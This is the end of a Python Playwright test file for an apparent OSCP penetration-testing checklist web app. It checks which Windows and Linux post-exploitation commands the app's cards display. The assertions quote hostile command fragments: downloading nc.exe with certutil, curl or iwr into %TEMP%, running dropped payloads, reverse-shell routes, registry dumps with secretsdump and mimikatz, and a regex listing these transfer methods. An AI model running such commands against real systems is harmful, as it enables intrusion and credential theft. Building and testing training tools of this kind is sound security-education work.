        p['steps'][p['steps'].index('cmd /c "%TEMP%\\ps.exe -c %TEMP%\\r.bat"') - 2].startswith('cmd /c "for %f in (nc.exe'), str(p['steps']))
    # 2026-12-12: v3-sa-postwin-standalone dropped from the tool-transfer check -
    # the card is now proof-first (reg save + secretsdump), not a tool-transfer
    # chain. The AD-set twin v3-sa-postwin is the one with the full RDP chain.
    bad = js("""const T=/certutil -urlcache|iwr |Invoke-WebRequest|tsclient/;
      return data.filter(i=>['v3-sa-37','v3-sa-39','v3-sa-42c','v3-sa-42d','v3-ad-1','v3-shell-2','v3-sa-postwin','v3-pivot-0'].includes(i.id))
        .filter(i=>{const L=(i.commands||[]).concat(i.alternatives||[]);
          const rdp=L.filter(c=>/RDP/.test(c.route||''));
          return !(rdp.some(c=>c.step&&/Remmina profile/.test(c.explanation))&&rdp.some(c=>c.cmd.startsWith('xfreerdp3'))&&rdp.some(c=>/^(cmd \\/c ")?copy \\\\\\\\tsclient/.test(c.cmd))&&rdp.some(c=>/^(cmd \\/c ")?certutil/.test(c.cmd))&&L.some(c=>c.cmd.startsWith('cmd /c "dir C:')||c.cmd.startsWith('cmd /c "if exist ')||c.cmd.startsWith('cmd /c "for %f in')))}).map(i=>i.id)""")
    chk('every tool-transfer card has the full RDP route and a file check', bad == [], str(bad))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');setLastRoute('');save();fields()")

    # ── post-ex in cmd after a potato: certutil, then curl -o, then powershell -c iwr ──
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');localStorage.removeItem('oscp-atlas-shell');state.active=0;setLastRoute('A shell on the box');save();fields();
          setPhase('AD Set: 3 High priv acc');setAccessChoice('v3-sa-postwin','A shell on the box');setMethodChoice('mimikatz');rememberCollapse('v3-sa-postwin',false);renderAll()""")
    page.wait_for_timeout(700)
    pc = js("""const c=document.querySelector('.task-card[data-id="v3-sa-postwin"]');
        return {shell:(c.querySelector('.shell-bar .access-chip.on')||{}).textContent,
          fold:[...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent)}""")
    chk('reverse-shell box: post-ex defaults to the cmd shell', (pc['shell'] or '').startswith('cmd'), str(pc['shell']))
    chk('cmd downloads: curl -o (never -OutFile) and powershell -c iwr, no bare iwr',
        any(c.startswith('cmd /c "curl ') and ' -o %TEMP%' in c and '-OutFile' not in c for c in pc['fold'])
        and any(c.startswith('cmd /c "powershell -c iwr') for c in pc['fold']) and not any(c.startswith('iwr ') for c in pc['fold']), str(pc['fold'][:6]))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');localStorage.removeItem('oscp-atlas-shell');setLastRoute('');save();fields()")

    # ── post-ex tab fixes: link steps, no spray on the AD card, /user: switch survives substitution ──
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');state.active=0;
          state.loot={creds:[{user:'Eric.Example',secret:'S3cret!',kind:'password',active:true}],flags:[]};save();fields();
          setPhase('AD Set: 3 High priv acc');setAccessChoice('v3-sa-postwin','A shell on the box');setShellChoice('cmd');rememberCollapse('v3-sa-postwin',false);renderAll()""")
    page.wait_for_timeout(700)
    pe = js("""const c=document.querySelector('.task-card[data-id="v3-sa-postwin"]');
      return {links:[...c.querySelectorAll('.cmd-block:not(.access-hide) .step-links .rl-btn')].map(b=>b.textContent),
        all:[...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent)}""")
    chk('AD post-ex: open-it-wide, 4 Pivot and 6 Spray & Paths link steps; dump links folded',
        {'Open it wide →', '4 Pivot →', '6 Spray & Paths →', 'Mimikatz reference commands →'} <= set(pe['links']), str(pe['links']))
    chk('AD post-ex: no spray or bloodhound commands left', not any(c.startswith('nxc smb') and '$ALL_IPS' in c or c.startswith('nxc smb 10.') and 'continue-on-success' in c or c.startswith('bloodhound-python') for c in pe['all']), str([c for c in pe['all'] if c.startswith(('nxc','bloodhound'))]))
    nu = [c for c in pe['all'] if c.startswith(('net use', 'cmd /c "net use'))]
    chk('"net use ... /user:k k" keeps /user: with an active credential set', nu and '/user:k k' in nu[0] and 'Eric.Example' not in nu[0], str(nu))
    moved = js("return ['v3-ad-6b','v3-adx-6','v3-adx-7'].map(i=>data.find(x=>x.id===i).phase)")
    chk('the three dump reference cards live in Reference: Credential Dumping', moved == ['Reference: Credential Dumping'] * 3, str(moved))
    chk('the AD proof card is gone and nothing points at it', not js("return data.some(i=>i.id==='v3-sa-43'||(i.seeAlso||[]).some(s=>s.id==='v3-sa-43'))"))
    js("state.loot={creds:[],flags:[]};localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');save();fields()")

    # ── v9: Linux PE shell-state bar ─────────────────────────────────────────────
    js("""localStorage.removeItem('oscp-atlas-linshell');localStorage.removeItem('oscp-atlas-lastroute');
          state={version:2,active:0,workspaces:[{...fresh('LX1'),target:'10.0.0.7',os:'linux'}],loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
          save();fields();setPhase('Standalone: Linux Privilege Escalation');setPage('checklist');rememberCollapse('v3-sa-30',false);renderAll()""")
    page.wait_for_timeout(600)
    lb = js("""const b=document.getElementById('lin-shell-bar');return b&&!b.hidden?[...b.querySelectorAll('.access-chip')].map(c=>c.textContent+(c.classList.contains('on')?'*':'')):null""")
    chk('Linux PE tab shows the shell-state bar, nothing picked on a fresh box',
        lb == ['Dumb reverse shell', 'Full TTY (upgraded)', 'SSH creds / key'], str(lb))
    chk('no PTY notes before a state is picked', js("return document.querySelectorAll('.pty-note').length") == 0)
    js("[...document.querySelectorAll('#lin-shell-bar .access-chip')].find(c=>c.textContent==='Dumb reverse shell').click()"); page.wait_for_timeout(500)
    notes = js("""return [...document.querySelectorAll('.pty-note')].map(n=>n.closest('.cmd-block').querySelector('code.cmd-code').textContent)""")
    chk('dumb shell: sudo/su lines carry the PTY note, and only those', notes and all(js("return needsPty(arguments[0])", c) for c in notes)
        and 'sudo -l' in notes and not any('grep -iE' in c or 'sudo -n' in c for c in notes), str(notes[:4]))
    chk('dumb shell: the bar says upgrade first and links the upgrade card',
        'upgrade the shell first' in js("return document.getElementById('lin-shell-bar').textContent"))
    chk('the pick is the box\'s last route', js("return boxLastRoute()") == 'Dumb reverse shell')
    js("[...document.querySelectorAll('#lin-shell-bar .access-chip')].find(c=>c.textContent==='SSH creds / key').click()"); page.wait_for_timeout(500)
    chk('SSH: no PTY notes', js("return document.querySelectorAll('.pty-note').length") == 0)
    js("localStorage.removeItem('oscp-atlas-linshell');setLastRoute('Rev shell (cmd)');renderAll()"); page.wait_for_timeout(400)
    chk('default from the last route: a reverse shell means dumb', js("return linShellState()") == 'dumb')
    chk('the bar is not on other tabs', js("setPhase('Standalone: Windows Privilege Escalation');renderAll();const b=document.getElementById('lin-shell-bar');return !b||b.hidden"))
    js("localStorage.removeItem('oscp-atlas-linshell');localStorage.removeItem('oscp-atlas-lastroute')")

    # ── 2026-12-11: combined "evil-winrm / rev shell" route split everywhere ──
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');
          state={version:2,active:0,workspaces:[{...fresh('WS1'),target:'10.0.0.5',os:'windows'}],loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
          save();fields();setPage('checklist');renderAll()""")
    chk('no card keeps the combined "evil-winrm / rev shell" route',
        not js("return data.some(i=>(i.commands||[]).concat(i.alternatives||[]).some(a=>[].concat(a.route||[]).includes('evil-winrm / rev shell')))"))
    order = js("""return ['v4-ad-lowpriv','v3-sa-42d','v3-sa-42c','v3-ad-1','v3-shell-2'].map(id=>JSON.stringify(data.find(i=>i.id===id).routeOrder))""")
    chk('the five split cards order cmd · PowerShell · RDP', all(o == '["cmd (rev shell)","PowerShell (evil-winrm)","RDP"]' for o in order), str(order))
    def routeview(cid, route):
        js("setPhase(arguments[0][0]);rememberCollapse(arguments[0][1],false);setAccessChoice(arguments[0][1],arguments[0][2]);renderAll()",
           [js("return data.find(i=>i.id===arguments[0]).phase", cid), cid, route]); page.wait_for_timeout(400)
        return js("""const c=document.querySelector('.task-card[data-id="'+arguments[0]+'"]');
          return [...c.querySelectorAll('.cmd-block')].filter(b=>!b.closest('.access-hide')&&!b.classList.contains('access-hide')).map(b=>(b.querySelector('code.cmd-code')||{}).textContent||'')""", cid)
    sp = routeview('v3-shell-2', 'PowerShell (evil-winrm)')
    chk('Shells & Payloads on PowerShell: Start-Process and Set-Content, no start /b, echo > run.vbs or mshta; iwr -OutFile',
        any(c.startswith('Start-Process ') for c in sp) and any(c.startswith('Set-Content ') for c in sp)
        and not any(c.startswith(('start /b', 'cmd /c "start /b', 'echo Set', 'cmd /c "echo Set', 'mshta', 'powershell -c "iwr')) for c in sp)
        and any(c.startswith('cmd /c "powershell -c iwr http') and '/nc.exe -OutFile %TEMP%' in c for c in sp), str(sp))
    sc = routeview('v3-shell-2', 'cmd (rev shell)')
    chk('Shells & Payloads on cmd: start /b, echo > run.vbs, curl -o; no Start-Process / Set-Content / bare iwr',
        any(c.startswith('cmd /c "start /b %TEMP%') for c in sc) and any(c.startswith('cmd /c "echo Set') for c in sc) and any(c.startswith('cmd /c "curl http') for c in sc)
        and not any(c.startswith(('Start-Process', 'Set-Content', 'iwr ')) for c in sc), str(sc))
    kc = routeview('v3-sa-42c', 'cmd (rev shell)')
    chk('kernel exploits on cmd: Get-HotFix / Get-CimInstance only through powershell -c',
        not any(c.startswith(('Get-HotFix', 'Get-CimInstance')) for c in kc) and any(c.startswith('powershell -c "Get-HotFix') for c in kc), str(kc))
    kp = routeview('v3-sa-42d', 'PowerShell (evil-winrm)')
    chk('internal services on PowerShell: the .NET port scan runs natively, not inside powershell -c "...$_..."',
        any(c.startswith('1..1024 |') for c in kp) and not any(c.startswith('powershell -c "1..1024') for c in kp), str(kp))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');setLastRoute('');renderAll()")

    # ── 2026-12-11: one home card per command on a Windows tab, link steps elsewhere ──
    dup = js("""const seen={};for(const i of data){if(!/Windows/.test(i.phase))continue;
        for(const a of (i.commands||[]).concat(i.alternatives||[])){const t=a.cmd.trim();if(!t)continue;
          (seen[i.phase+'|'+t]=seen[i.phase+'|'+t]||new Set()).add(i.id)}}
        return Object.entries(seen).filter(([k,s])=>s.size>1).map(([k,s])=>k.split('|')[1]+' <- '+[...s].join(','))""")
    allow = ["xfreerdp3 /v:", 'listener_add --addr ', 'net localgroup administrators', 'sc.exe qc <ServiceName>', 'cmd /c "sc.exe stop <ServiceName> && sc.exe start <ServiceName>"', 'cmdkey /list']
    chk('Windows tabs: repeated commands are only the allowlisted / role-twin ones',
        all(any(d.startswith(a) for a in allow) for d in dup), str(dup))
    # 2026-12-12: v4-wpe-read deleted; its leads live on v3-sa-37 + v3-sa-37b.
    links = js("""const L=id=>{const r=data.find(i=>i.id===id);return r?r.commands.concat(r.alternatives).filter(a=>a.step&&a.links).flatMap(a=>a.links.map(l=>l[0])):[]};
        return {sa37:L('v3-sa-37'),k42c:L('v3-sa-42c'),pot:L('v3-sa-39'),grp:L('v3-sa-42b'),svc:L('v3-sa-38'),sch:L('v3-sa-40'),post:L('v3-sa-postwin-standalone')}""")
    chk('the removed copies became link steps to their home cards (v3-sa-37 now points at v3-sa-37b instead of v4-wpe-read)',
        {'v3-wpe-0', 'v3-sa-37b'} <= set(links['sa37']) and 'v3-wpe-0' in links['k42c']
        and 'v3-sa-42b' in links['pot'] and 'v3-wpe-1' in links['grp'] and 'v3-wpe-10' in links['svc']
        and 'v3-wpe-11' in links['sch'] and 'v8-sa-proof-win' in links['post'], str(links))

    # ── 2026-12-11: evil-winrm download/upload use forward slashes ──
    # the MSSQL card's upload runs inside impacket-mssqlclient, not evil-winrm
    chk('no evil-winrm download/upload line has a backslash path',
        not js("return data.some(i=>i.id!=='v6-exp-mssql'&&(i.commands||[]).concat(i.alternatives||[]).some(a=>/^(download|upload) /.test(a.cmd)&&a.cmd.includes('\\\\')))"))
    chk('the WinPEAS download line uses forward slashes and notes the launch folder',
        js("""const a=data.find(i=>i.id==='v3-sa-37').alternatives.find(x=>/^download /.test(x.cmd));
            return a.cmd==='download C:/Users/<USER>/AppData/Local/Temp/wp.txt wp.txt'&&/folder you launched evil-winrm from/.test(a.explanation)"""))

    chk('no JS errors', not errors, str(errors))

chk.finish()
